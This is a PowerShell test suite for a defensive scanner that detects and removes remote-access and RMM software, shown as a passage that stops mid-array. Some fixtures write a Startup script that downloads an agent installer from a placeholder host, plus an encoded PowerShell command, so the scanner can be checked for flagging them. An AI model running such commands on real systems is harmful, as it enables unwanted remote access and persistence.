$ErrorActionPreference = 'Stop'
$repoRoot = Split-Path -Parent $PSScriptRoot
$modulePath = Join-Path $repoRoot 'scripts\CompuTek.Scanner.Common.psm1'
$catalogPath = Join-Path $repoRoot 'scripts\RemoteAccessSignatures.json'
$scannerModule = Import-Module $modulePath -Force -PassThru

$script:Failures = 0
function Assert-True {
    param([bool]$Condition, [string]$Message)
    if ($Condition) {
        Write-Host "PASS: $Message" -ForegroundColor Green
    } else {
        $script:Failures++
        Write-Host "FAIL: $Message" -ForegroundColor Red
    }
}

function New-TestEvidence {
    param([hashtable]$Overrides)
    $values = [ordered]@{
        ArtifactType='File';Name='';DisplayName='';Path='';CommandLine='';ProductName=''
        FileDescription='';OriginalFilename='';PackageName='';FileName='';Publisher='';Signer=''
    }
    foreach ($key in $Overrides.Keys) { $values[$key] = $Overrides[$key] }
    return [pscustomobject]$values
}

$catalog = Get-CompuTekCatalog -Path $catalogPath
# Test product-specific metadata independently of the installation name.
$addedFamilies = @(
    @('komari-agent','komari-agent.exe','Komari Agent'),
    @('net-monitor-employees','nmep_ctrlagent.exe','Net Monitor for Employees Agent'),
    @('gorelo-rmm','Gorelo.RemoteManagement.Agent.exe','Gorelo RMM'),
    @('goto-term','GoToTerm.exe','GoToTerm'),
    @('itarian-rmm','ITSMService.exe','ITSMService'),
    @('pdq-connect','pdq-connect-agent.exe','PDQConnectAgent'),
    @('pdq-deploy','PDQDeployRunner.exe','PDQDeployRunner-1')
)
foreach ($case in $addedFamilies) {
    foreach ($record in @(
        (New-TestEvidence @{FileName=$case[1]}),
        (New-TestEvidence @{FileName='renamed.exe';OriginalFilename=$case[1]}),
        (New-TestEvidence @{ArtifactType='Service';Name=$case[2]})
    )) {
        $hits=@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $record)
        Assert-True ($hits.Count -eq 1 -and $hits[0].Product.id -eq $case[0]) "Unique $($case[0]) match for $($record.Name) $($record.FileName) $($record.OriginalFilename)"
    }
}
foreach ($neutral in 'winpty-agent.exe','ITSM Service','PDQ Inventory','GoTo Meeting','agent.exe') {
    $record=New-TestEvidence @{Name=$neutral;FileName=$neutral;OriginalFilename=$neutral}
    $hits=@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $record)
    Assert-True (@($hits | Where-Object {$_.Product.id -in ($addedFamilies | ForEach-Object {$_[0]})}).Count -eq 0) "No new product inferred from $neutral alone"
}

$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='AweSun'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'awesun'}).Count -eq 1) 'Recognizes awesun registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='DeskRoll Unattended Access'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'deskroll'}).Count -eq 1) 'Recognizes deskroll registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='Microsoft Remote Help'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'intune-remote-help'}).Count -eq 1) 'Recognizes intune-remote-help registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='TSplus Remote Support'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'tsplus-support'}).Count -eq 1) 'Recognizes tsplus-support registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='SuperOps Agent'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'superops'}).Count -eq 1) 'Recognizes superops registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='Automox Agent'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'automox'}).Count -eq 1) 'Recognizes automox registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='NetBird (private network)'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'netbird'}).Count -eq 1) 'Recognizes netbird registration'
$sample = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='Tailscale (private network)'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $sample | Where-Object {$_.Product.id -eq 'tailscale'}).Count -eq 1) 'Recognizes tailscale registration'
foreach ($relativePath in @(
    'scripts\CompuTek.Scanner.Common.psm1',
    'scripts\RemoteAccessScanAndRemove.ps1',
    'scripts\PostScam_SystemIntegrityScanner.ps1',
    'scripts\IT_Technician_Toolbox.ps1',
    'scripts\FinalSystemCheck_CompuTek.ps1',
    'scripts\PreClone.ps1'
)) {
    $tokens = $null
    $parseErrors = $null
    [void][System.Management.Automation.Language.Parser]::ParseFile((Join-Path $repoRoot $relativePath),[ref]$tokens,[ref]$parseErrors)
    Assert-True (@($parseErrors).Count -eq 0) "$relativePath parses in Windows PowerShell"
}
Assert-True (@($catalog.products).Count -ge 80) 'Catalog contains at least 80 remote-access/RMM product families'
Assert-True (@($catalog.products.id | Sort-Object -Unique).Count -eq @($catalog.products).Count) 'Catalog product IDs are unique'
$septemberCatalogAdditions = @('desktopnow','heartbeat-rm','immybot','miradore','monitic','myivo','netviewer','pcanywhere','remotecall','remoteview','servereye','tiflux','turbomeeting')
Assert-True (@($septemberCatalogAdditions | Where-Object {$_ -notin $catalog.products.id}).Count -eq 0) 'The September signature update retains every reviewed new product family'
Assert-True ($catalog.catalogVersion -eq '2026.12.31.1' -and @($catalog.managedIdentities.syncro.shopSubdomainSha256).Count -gt 0) 'The updated catalog version preserves the approved CompuTek managed-identity protection'
$msp360 = New-TestEvidence @{ArtifactType='Service';Name='MSP360 RMM Agent';Path='C:\Program Files\RMM Agent\RMM.Agent.exe';FileName='RMM.Agent.exe'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $msp360 | Where-Object {$_.Product.id -eq 'msp360-rmm'}).Count -eq 1) 'MSP360 RMM service is identified with vendor-specific identity and executable'
$msp360 = New-TestEvidence @{ArtifactType='File';FileName='document.exe';OriginalFilename='RMM.Agent.Launcher.exe';Path='C:\Users\Fixture\Downloads\document.exe'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $msp360 | Where-Object {$_.Product.id -eq 'msp360-rmm'}).Count -eq 1) 'MSP360 RMM original executable identity remains detectable after rename'
$genericRmm = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName='RMM Agent';Path='C:\Program Files\OtherAgent'}
Assert-True (@(Find-CompuTekProductMatch -Catalog $catalog -Evidence $genericRmm | Where-Object {$_.Product.id -eq 'msp360-rmm'}).Count -eq 0) 'Generic RMM Agent label alone is not attributed to MSP360'
Assert-True (@($catalog.products | Where-Object {$_.id -in @('gotoassist','goto-opener','team-remote-desktop','vnc-viewer-generic')}).Count -eq 4) 'The signature update does not remove existing GoTo, Store-app, or generic VNC coverage'
Assert-True (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Local\Microsoft\Teams\current\Teams.exe' -CompanyName 'Microsoft Corporation' -Signer 'CN=Microsoft Corporation' -SignatureStatus 'Valid') 'A valid Microsoft-signed Teams executable in its expected per-user folder is trusted'
Assert-True (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Local\Microsoft\OneDrive\OneDrive.exe' -CompanyName 'Microsoft Corporation' -Signer 'CN=Microsoft Corporation' -SignatureStatus 'Valid') 'A valid Microsoft-signed OneDrive executable in its expected per-user folder is trusted'
Assert-True (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Local\Microsoft\OneDrive\26.150.0804.0011\OneDriveLauncher.exe' -CompanyName 'Microsoft Corporation' -Signer 'CN=Microsoft Corporation' -SignatureStatus 'Valid' -ArtifactType ScheduledTask -Name 'OneDrive Startup Task') 'The signed versioned OneDriveLauncher scheduled task is trusted'
Assert-True (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Local\Microsoft\WindowsApps\MSTeams_8wekyb3d8bbwe\ms-teams.exe' -SignatureStatus 'InspectionFailed' -ArtifactType RunKey -Name Teams -CommandLine '"C:\Users\Victim\AppData\Local\Microsoft\WindowsApps\MSTeams_8wekyb3d8bbwe\ms-teams.exe" msteams:system-initiated') 'The exact Microsoft Store Teams startup alias is trusted even though execution aliases cannot be signature-inspected'
Assert-True (-not (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Local\Microsoft\WindowsApps\MSTeams_8wekyb3d8bbwe\ms-teams.exe' -SignatureStatus 'InspectionFailed' -ArtifactType RunKey -Name Teams -CommandLine 'malware.exe')) 'A Teams-looking Run value without the expected Store URI remains suspicious'
Assert-True (-not (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Local\Microsoft\Teams\current\Teams.exe' -CompanyName 'Microsoft Corporation' -Signer '' -SignatureStatus 'NotSigned')) 'An unsigned Teams-named executable is not trusted'
Assert-True (-not (Test-CompuTekTrustedMicrosoftApplication -Path 'C:\Users\Victim\AppData\Roaming\Adobe\Teams.exe' -CompanyName 'Microsoft Corporation' -Signer 'CN=Microsoft Corporation' -SignatureStatus 'Valid')) 'A Teams-named executable outside Microsoft expected folders is still suspicious'
Assert-True (Test-CompuTekTrustedApplication -Path 'C:\Users\Victim\AppData\Local\OpenAI\Codex\bin\x64\codex.exe' -CompanyName 'OpenAI OpCo, LLC' -Signer 'CN=OpenAI OpCo, LLC' -SignatureStatus 'Valid') 'A valid OpenAI-signed Codex executable in its exact application folder is trusted'
Assert-True (Test-CompuTekTrustedApplication -Path 'C:\Users\Victim\AppData\Local\PowerToys\PowerToys.exe' -CompanyName 'Microsoft Corporation' -Signer 'CN=Microsoft Corporation' -SignatureStatus 'Valid') 'A valid Microsoft-signed PowerToys executable in its exact application folder is trusted'
Assert-True (Test-CompuTekTrustedApplication -Path 'C:\Users\Victim\AppData\Local\Mozilla Firefox\firefox.exe' -CompanyName 'Mozilla Corporation' -Signer 'CN=Mozilla Corporation' -SignatureStatus 'Valid') 'A valid Mozilla-signed per-user Firefox executable is trusted'
Assert-True (-not (Test-CompuTekTrustedApplication -Path 'C:\Users\Victim\AppData\Roaming\OpenAI\codex.exe' -CompanyName 'OpenAI OpCo, LLC' -Signer 'CN=OpenAI OpCo, LLC' -SignatureStatus 'Valid')) 'A signed lookalike outside the exact Codex folder remains reviewable'
Assert-True (-not (Test-CompuTekTrustedApplication -Path 'C:\Users\Victim\AppData\Local\OpenAI\Codex\bin\x64\codex.exe' -CompanyName 'OpenAI OpCo, LLC' -Signer '' -SignatureStatus 'NotSigned')) 'An unsigned Codex lookalike remains reviewable'

$remediationSource = Get-Content -LiteralPath (Join-Path $repoRoot 'scripts\RemoteAccessScanAndRemove.ps1') -Raw
Assert-True ($remediationSource -notmatch '\bScanOnly\b' -and $remediationSource -match 'SOFTWARE REQUIRING TECHNICIAN REVIEW' -and $remediationSource -match 'Show-CandidateSummary') 'Every reviewable remote-access finding is displayed before technician decisions'
Assert-True ($remediationSource -match 'Which agent numbers should be kept' -and $remediationSource -match 'KEEP NONE' -and $remediationSource -match 'Which agent numbers should be removed' -and $remediationSource -match 'Every agent must be classified') 'Technician must explicitly classify every numbered agent and is shown the KEEP NONE option'
Assert-True ($remediationSource -match 'PROTECTED COMPUTEK ACCESS' -and $remediationSource -match 'ProtectedCompuTekAccess\.json' -and $remediationSource -match 'Protected CompuTek access cannot be selected or removed') 'Verified CompuTek access is visibly protected and excluded from technician removal choices'
Assert-True ($remediationSource -match 'Safe choice when unsure: KEEP ALL, then REMOVE NONE' -and $remediationSource -match 'COMPUTEK OWNERSHIP NOT VERIFIED') 'Uncertain Splashtop findings tell lower-level technicians to keep and escalate instead of guessing'
Assert-True ($remediationSource -match 'OPEN 1' -and $remediationSource -match 'Open-CandidateInstallerFiles' -and $remediationSource -match '/select,' -and $remediationSource -match "Start-Process -FilePath 'explorer\.exe'") 'Technicians can show a numbered agent downloaded installer file in File Explorer before deciding'
Assert-True ($remediationSource -match "decisionConfirmation -ieq 'YES'" -and $remediationSource -notmatch 'CONFIRM DECISIONS|APPLY REMOVALS' -and $remediationSource -notmatch 'A for all') 'One simple typed YES authorizes only the technician-selected removals'
Assert-True ($remediationSource -match 'PreservedRemoteToolData' -and $remediationSource -match 'TechnicianDecisions\.json') 'Operational evidence and technician decisions are preserved'
Assert-True ($remediationSource -match 'PortableMedia-\$fileSystem-NormalPermissions' -and $remediationSource -notmatch '\bSet-Acl\b' -and $remediationSource -notmatch 'SetAccessRuleProtection') 'USB evidence keeps normal inherited permissions so technicians can remove old scan folders without elevation'
Assert-True ($remediationSource -match 'COMPUTEK_SCANNER_PORTABLE_ROOT' -and $remediationSource -match 'CompuTekData' -and $remediationSource -match 'EvidenceStorageSecurity') 'Cases, decisions, and quarantine evidence are stored and labeled on the service USB'
Assert-True ($remediationSource -match 'sc\.exe delete' -and $remediationSource -match 'Unregister-ScheduledTask') 'Full removal deletes residual service and scheduled-task persistence'
Assert-True ($remediationSource -match 'RemovalVerified' -and $remediationSource -match 'NotVerified-ScanIncomplete') 'Removal is only verified after a complete follow-up scan'
Assert-True ($remediationSource -match 'retry after blockers were stopped' -and $remediationSource -match 'Stop-CandidateServices' -and $remediationSource -match 'Stop-CandidateProcesses') 'A failed vendor uninstall is retried once after exact related blockers are stopped'
Assert-True ($remediationSource -match 'ManualRemovalRequired\.txt' -and $remediationSource -match 'TECHNICIAN ACTION REQUIRED' -and $remediationSource -match 'RemainingLocations') 'Incomplete removals show and save exact locations for manual technician work'
Assert-True ($remediationSource -match '\$attentionRequired' -and $remediationSource -match 'NotVerified-ScanFailed' -and $remediationSource -match 'do not manually delete files' -and $remediationSource -match 'exit \$\(if\(\$attentionRequired\)\{3\}else\{0\}\)') 'Incomplete or failed verification returns an attention result and never implies that removal was verified'
Assert-True ($remediationSource -match 'Get-CompuTekAttentionReason' -and $remediationSource -match '__COMPUTEK_RESULT_REASON__:' -and $remediationSource -match 'RemainingFindings' -and $remediationSource -match 'RemainingLocations') 'Attention result includes the affected product, remaining count, and an exact location when available'

$moduleSource = Get-Content -LiteralPath $modulePath -Raw
Assert-True ($moduleSource -match 'TaskPath\s*= \$task\.TaskPath' -and $moduleSource -match 'SourcePath = \$file\.FullName') 'Task and Startup-file source locations are retained for exact removal'
Assert-True ($moduleSource -notmatch "HeuristicReason\s*=\s*'Recent unsigned or invalidly signed executable") 'Unsigned Temp files alone are not treated as remote-access removal candidates'
Assert-True ($moduleSource -match '\$displayVersion\s*=\s*Get-CompuTekPropertyValue \$p ''DisplayVersion''' -and $moduleSource -match 'DisplayVersion\s+=\s+\$Artifact\.DisplayVersion') 'Installed-program versions are retained in findings for version-aware grouping'
Assert-True ($moduleSource -match '\$actionableMatches\s*=\s*@\(\$matches \| Where-Object \{\$_.Product.category -ne ''native-feature''\}\)' -and $moduleSource -match 'Post-Scam event evidence handles') 'Ordinary built-in Windows remote features are excluded from removal findings'
Assert-True ($moduleSource -match 'Test-CompuTekTrustedApplication' -and $moduleSource -match "ArtifactType -eq 'Process'[\s\S]+?ConnectionCount -gt 0[\s\S]+?Test-CompuTekTrustedApplication") 'Exact signed Teams, OneDrive, Codex, PowerToys, and Firefox applications are excluded from the generic user-writable network heuristic'
Assert-True ($moduleSource -match 'Get-CompuTekStartupCommandInfo' -and $moduleSource -match 'StartupReinstallRisk' -and $moduleSource -match '\.StartupItems\.csv') 'Every Startup folder item is inventoried and reinstall-capable commands are preserved in separate reports'
Assert-True ($moduleSource -match 'Get-AppxPackage -AllUsers' -and $moduleSource -match '\$currentUserPackages\s*=\s*@\(Get-AppxPackage' -and $moduleSource -match 'Get-StartApps') 'Store-app collection always combines all-user, current-user, and Start-app registration views'
Assert-True ($moduleSource -match 'Get-CompuTekPropertyValue \$product ''storeProductIds''') 'Optional Store product IDs are read safely under strict mode'
Assert-True ($remediationSource -match 'Remove-CandidateStoreProducts' -and $remediationSource -match 'AppxRemovalSucceeded' -and $remediationSource -match "'--source','msstore'" -and $remediationSource -match "'--disable-interactivity'") 'A failed or unavailable AppX removal can use the selected product exact Store ID before verification'
Assert-True ($remediationSource -match 'Test-CandidateHasKeptProductPeer' -and $remediationSource -match 'AllowProductWideStoreFallback' -and $remediationSource -match 'another version of this product was approved to keep') 'Product-wide Store fallback is blocked when a different version was approved to keep'
Assert-True ($moduleSource -match '\$inspectExecutableMetadata = \(\$file\.Extension[^\r\n]+\$DeepScan') 'Deep Scan inspects metadata in old executables so renamed dormant tools are not limited by lookback age'
Assert-True ($remediationSource -match 'Remove-CandidateStartupItems' -and $remediationSource -match 'startup-folder reinstall item' -and $remediationSource -match 'RemainingStartupItems' -and $remediationSource -match 'After-remediation startup inventory') 'Approved Startup relaunch items are quarantined before uninstall and checked by the follow-up scan'
Assert-True ($remediationSource -match 'Get-CandidateFirewallRuleTargets' -and $remediationSource -match 'Remove-NetFirewallRule -InputObject \$rule' -and $remediationSource -match 'Get-CandidateRemainingFirewallRules' -and $remediationSource -match 'RemainingFirewallRules') 'Approved removals delete only associated firewall rules and verify that they are gone'
Assert-True ($remediationSource -match 'Test-FindingIsIndependentProductCopy' -and $remediationSource -match "ArtifactType -in @\('InstalledProgram','AppxPackage'\)") 'Installed programs and Store packages anchor component evidence without merging independent portable copies'
Assert-True ($moduleSource -match 'Required file coverage under' -and $moduleSource -match 'Add-CompuTekCollectorFailure \$coverageMessage' -and $moduleSource -match 'Test-CompuTekKnownWindowsProtectedCoveragePath' -and $remediationSource -match 'REMEDIATION LOCKED: Required scan coverage is incomplete') 'Unexpected required file-access gaps lock remediation while known Windows-protected paths remain explicit limitations'
Assert-True ($remediationSource.IndexOf('REMEDIATION LOCKED: Required scan coverage is incomplete') -lt $remediationSource.IndexOf('New-RemovalCandidates -Findings $scan.Findings')) 'The initial completeness gate runs before any technician removal candidates are created'
$coverageClassification = & $scannerModule {
    [pscustomobject]@{
        UpdateProvider = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'Microsoft\UOPProviders\Microsoft.Windows.Update.AutomaticAppUpdater')
        OtherProvider = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'Microsoft\UOPProviders\Microsoft.Windows.Update.AutomaticAppUpdaterCopy')
        WindowsDefenderProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'Microsoft\Windows Defender\Scans')
        DefenderForEndpointProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'Microsoft\Windows Defender Advanced Threat Protection\DataCollection')
        CapabilityAccessProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'Microsoft\Windows\CapabilityAccessManager')
        MicrosoftSystemDataProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'Microsoft\Windows\SystemData')
        MicrosoftFeedsProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path 'C:\Users\Mary Ann\AppData\Local\Microsoft\Feeds\{5588ACFD-6436-411B-A5CE-666AE6A92D3D}~'
        McAfeeProxyDataProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'McAfee\Proxy\data')
        OtherMcAfeeFolderProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'McAfee\UnknownRemoteAgent')
        HiddenScreenConnectProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'ScreenConnect Client (test)')
        UnknownVendorProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path (Join-Path $env:ProgramData 'UnknownVendor\LockedAgent')
        UnknownUserAgentProtected = Test-CompuTekKnownWindowsProtectedCoveragePath -Path 'C:\Users\Mary Ann\AppData\Local\UnknownVendor\HiddenAgent'
    }
}
Assert-True ($coverageClassification.UpdateProvider -and -not $coverageClassification.OtherProvider) 'Only the exact protected Windows Update provider is a coverage note'
Assert-True ($coverageClassification.WindowsDefenderProtected -and $coverageClassification.DefenderForEndpointProtected -and $coverageClassification.CapabilityAccessProtected -and $coverageClassification.MicrosoftSystemDataProtected -and $coverageClassification.MicrosoftFeedsProtected -and $coverageClassification.McAfeeProxyDataProtected -and -not $coverageClassification.OtherMcAfeeFolderProtected -and -not $coverageClassification.HiddenScreenConnectProtected -and -not $coverageClassification.UnknownVendorProtected -and -not $coverageClassification.UnknownUserAgentProtected) 'Only explicit Windows/security-product protected namespaces are non-blocking; hidden or unknown ProgramData/AppData agents still fail closed'
Assert-True ($moduleSource -match 'supersedesProductIds' -and @($catalog.products | Where-Object {$_.id -eq 'logmein-rescue'}).supersedesProductIds -contains 'logmein') 'A specific LogMeIn Rescue match suppresses the broad LogMeIn family match for the same artifact'
Assert-True ($remediationSource -match 'Wait-CompuTekTransientVendorCleanup' -and $remediationSource -match 'Waiting for the vendor uninstaller to finish its temporary cleanup before verification') 'Verification waits briefly for self-cleaning vendor uninstallers instead of flagging their temporary removal process as leftover software'

$singleEndpointArtifacts = @(& $scannerModule {
    function Get-CimInstance {
        [pscustomobject]@{
            ExecutablePath = $null
            CommandLine = '"C:\Temp\agent.exe"'
            ProcessId = 42
            Name = 'agent.exe'
        }
    }
    try {
        Get-CompuTekProcessArtifacts -ConnectionMap @{'42'='203.0.113.10:443'}
    } finally {
        Remove-Item Function:\Get-CimInstance -Force -ErrorAction SilentlyContinue
    }
})
Assert-True ($singleEndpointArtifacts.Count -eq 1 -and $singleEndpointArtifacts[0].ConnectionCount -eq 1) 'Process inventory handles a single active remote endpoint without failing the scan'
$emptyTcpMap = & $scannerModule {
    function Get-NetTCPConnection { throw 'No MSFT_NetTCPConnection objects found with property State equal to Established.' }
    try { Get-CompuTekTcpProcessMap } finally { Remove-Item Function:\Get-NetTCPConnection -Force -ErrorAction SilentlyContinue }
}
Assert-True ($emptyTcpMap.Count -eq 0) 'No established TCP connections is a successful empty inventory rather than a collection failure'

$malformedStartupPath = 'https://portal.example.invalid/start?source=Windows|Startup'
Assert-True ($null -eq (Get-CompuTekSafeFileName $malformedStartupPath)) 'A Startup URL with filename-invalid characters is handled without throwing'
$malformedPathEvidence = New-TestEvidence @{ArtifactType='StartupFile';Name='Vendor Portal';DisplayName='Vendor Portal';Path=$malformedStartupPath;CommandLine=$malformedStartupPath}
$malformedPathMatches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $malformedPathEvidence)
Assert-True ($malformedPathMatches.Count -eq 0) 'Malformed or URL-style artifact paths do not abort remote-product analysis'
Assert-True ($remediationSource -notmatch '\[IO\.Path\]::GetFileName') 'Finding display uses the guarded filename parser and cannot repeat the analysis crash'

$artifactRoot = [IO.Path]::GetFullPath((Join-Path $repoRoot 'artifacts'))
$traversalRoot = Join-Path $artifactRoot ('TraversalTest-' + [Guid]::NewGuid().ToString('N'))
try {
    $current = New-Item -Path $traversalRoot -ItemType Directory -Force
    $expectedFile = Join-Path $current.FullName 'ScreenConnect.ClientService.exe'
    Set-Content -LiteralPath $expectedFile -Value 'test' -Encoding ASCII
    foreach ($depth in 1..6) { $current = New-Item -Path (Join-Path $current.FullName ("Depth$depth")) -ItemType Directory -Force }
    $tooDeepFile = Join-Path $current.FullName 'AnyDesk.exe'
    Set-Content -LiteralPath $tooDeepFile -Value 'test' -Encoding ASCII
    $traversalResults = @(& $scannerModule { param($root) Get-CompuTekCandidateFilesSafe -Root $root -Extensions @('.exe') -MaxDepth 5 } $traversalRoot)
    Assert-True ($traversalResults.FullName -contains $expectedFile) 'Bounded file discovery finds ScreenConnect executables in a scanned high-risk folder'
    Assert-True ($traversalResults.FullName -notcontains $tooDeepFile) 'Normal file discovery honors its depth boundary; Deep Scan is required beyond it'
} finally {
    $resolvedTraversalRoot = [IO.Path]::GetFullPath($traversalRoot)
    if ($resolvedTraversalRoot.StartsWith($artifactRoot + [IO.Path]::DirectorySeparatorChar,[StringComparison]::OrdinalIgnoreCase) -and (Test-Path -LiteralPath $resolvedTraversalRoot)) {
        Remove-Item -LiteralPath $resolvedTraversalRoot -Recurse -Force
    }
}

$startupTestRoot = Join-Path $artifactRoot ('StartupInspectionTest-' + [Guid]::NewGuid().ToString('N'))
try {
    New-Item -Path $startupTestRoot -ItemType Directory -Force | Out-Null
    $reinstallerPath = Join-Path $startupTestRoot 'SupportAgentUpdate.cmd'
    $benignPath = Join-Path $startupTestRoot 'OpenNotes.cmd'
    $encodedPath = Join-Path $startupTestRoot 'EncodedUpdate.cmd'
    Set-Content -LiteralPath $reinstallerPath -Value 'powershell.exe -NoProfile -Command "Invoke-WebRequest https://example.invalid/SupportAgentSetup.exe -OutFile $env:TEMP\SupportAgentSetup.exe"' -Encoding ASCII
    Set-Content -LiteralPath $benignPath -Value 'notepad.exe' -Encoding ASCII
    Set-Content -LiteralPath $encodedPath -Value 'powershell.exe -NoProfile -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0AA==' -Encoding ASCII
    $reinstallerInfo = Get-CompuTekStartupCommandInfo -File (Get-Item -LiteralPath $reinstallerPath)
    $benignInfo = Get-CompuTekStartupCommandInfo -File (Get-Item -LiteralPath $benignPath)
    $encodedInfo = Get-CompuTekStartupCommandInfo -File (Get-Item -LiteralPath $encodedPath)
    Assert-True ($reinstallerInfo.ReinstallRisk -and $reinstallerInfo.AnalysisText -match 'Invoke-WebRequest') 'A Startup script that redownloads an agent is marked as a reinstall risk'
    Assert-True (-not $benignInfo.ReinstallRisk) 'A benign Startup script is inventoried without being flagged as a reinstall risk'
    Assert-True $encodedInfo.ReinstallRisk 'An encoded PowerShell command in Startup is marked for technician review'

    $startupReportDirectory = Join-Path $startupTestRoot 'Report'
    $syntheticStartup = [pscustomobject]@{
        Name='SupportAgentUpdate.cmd';SourcePath=$reinstallerPath;StartupTarget=$reinstallerPath;StartupArguments=''
        StartupReinstallRisk=$true;HeuristicReason='Startup folder item can download or reinstall software at sign-in'
        CommandLine=$reinstallerInfo.AnalysisText;LastWriteTimeUtc=(Get-Date).ToUniversalTime();OriginalFilename=$null
        CompanyName=$null;Signer=$null;SignatureStatus='Unknown'
    }
    $syntheticScan = [pscustomobject]@{Findings=@();StartupInventory=@($syntheticStartup)}
    $startupReport = Export-CompuTekScanReport -Scan $syntheticScan -Directory $startupReportDirectory -BaseName 'StartupTest'
    Assert-True ((Test-Path -LiteralPath $startupReport.StartupJson) -and (Test-Path -LiteralPath $startupReport.StartupCsv) -and ((Get-Content -LiteralPath $startupReport.StartupCsv -Raw) -match 'SupportAgentUpdate\.cmd')) 'Startup inventory JSON and CSV reports retain the exact Startup item'

    $emptyStartupReport = Export-CompuTekScanReport -Scan ([pscustomobject]@{Findings=@();StartupInventory=@()}) -Directory $startupReportDirectory -BaseName 'EmptyStartupTest'
    Assert-True ((Get-Content $emptyStartupReport.Summary -Raw) -match 'INCOMPLETE OR UNKNOWN') 'Missing scan status does not imply a clean machine'
    $partial = Export-CompuTekScanReport -Directory $startupReportDirectory -BaseName 'Partial' -Scan ([pscustomobject]@{Findings=@([pscustomobject]@{ProductName='DeskRoll';Disposition='KnownRemoteAccessSoftware';Path='example.exe'});StartupInventory=@();IsComplete=$false;Errors=@('offline')})
    $body = Get-Content $partial.Summary -Raw
    Assert-True ($body -match 'DeskRoll' -and $body -match 'offline' -and $body -match 'example.exe') 'Summary preserves findings and collection failures'
    Assert-True ((Test-Path -LiteralPath $emptyStartupReport.StartupCsv) -and ((Get-Content -LiteralPath $emptyStartupReport.StartupCsv -Raw) -match 'StartupReinstallRisk')) 'An empty Startup inventory still produces a readable CSV with column headings'
} finally {
    $resolvedStartupTestRoot = [IO.Path]::GetFullPath($startupTestRoot)
    if ($resolvedStartupTestRoot.StartsWith($artifactRoot + [IO.Path]::DirectorySeparatorChar,[StringComparison]::OrdinalIgnoreCase) -and (Test-Path -LiteralPath $resolvedStartupTestRoot)) {
        Remove-Item -LiteralPath $resolvedStartupTestRoot -Recurse -Force
    }
}

$currentUserStoreArtifacts = @(& $scannerModule {
    function Get-AppxPackage {
        [CmdletBinding()]
        param([switch]$AllUsers)
        if ($AllUsers) { return @() }
        return [pscustomobject]@{
            Name='YellowElephantProductions.TeamRemoteDesktop'
            PackageFullName='YellowElephantProductions.TeamRemoteDesktop_1.0.0.0_x64__p3e1zgp7z7szg'
            PackageFamilyName='YellowElephantProductions.TeamRemoteDesktop_p3e1zgp7z7szg'
            InstallLocation='C:\Program Files\WindowsApps\YellowElephantProductions.TeamRemoteDesktop_1.0.0.0_x64__p3e1zgp7z7szg'
            Publisher='CN=Yellow Elephant Productions';Version=[version]'1.0.0.0'
        }
    }
    function Get-StartApps { [CmdletBinding()] param(); return @() }
    try { Get-CompuTekAppxArtifacts } finally {
        Remove-Item Function:\Get-AppxPackage -Force -ErrorAction SilentlyContinue
        Remove-Item Function:\Get-StartApps -Force -ErrorAction SilentlyContinue
    }
})
Assert-True ($currentUserStoreArtifacts.Count -eq 1 -and $currentUserStoreArtifacts[0].PackageFullName -match 'TeamRemoteDesktop') 'A Store package omitted by -AllUsers is retained from the always-run current-user query'

$startAppFallbackArtifacts = @(& $scannerModule {
    function Get-AppxPackage { [CmdletBinding()] param([switch]$AllUsers); return @() }
    function Get-StartApps {
        [CmdletBinding()]
        param()
        return @(
            [pscustomobject]@{Name='TeamViewer Remote';AppID='TeamViewer.Remote'},
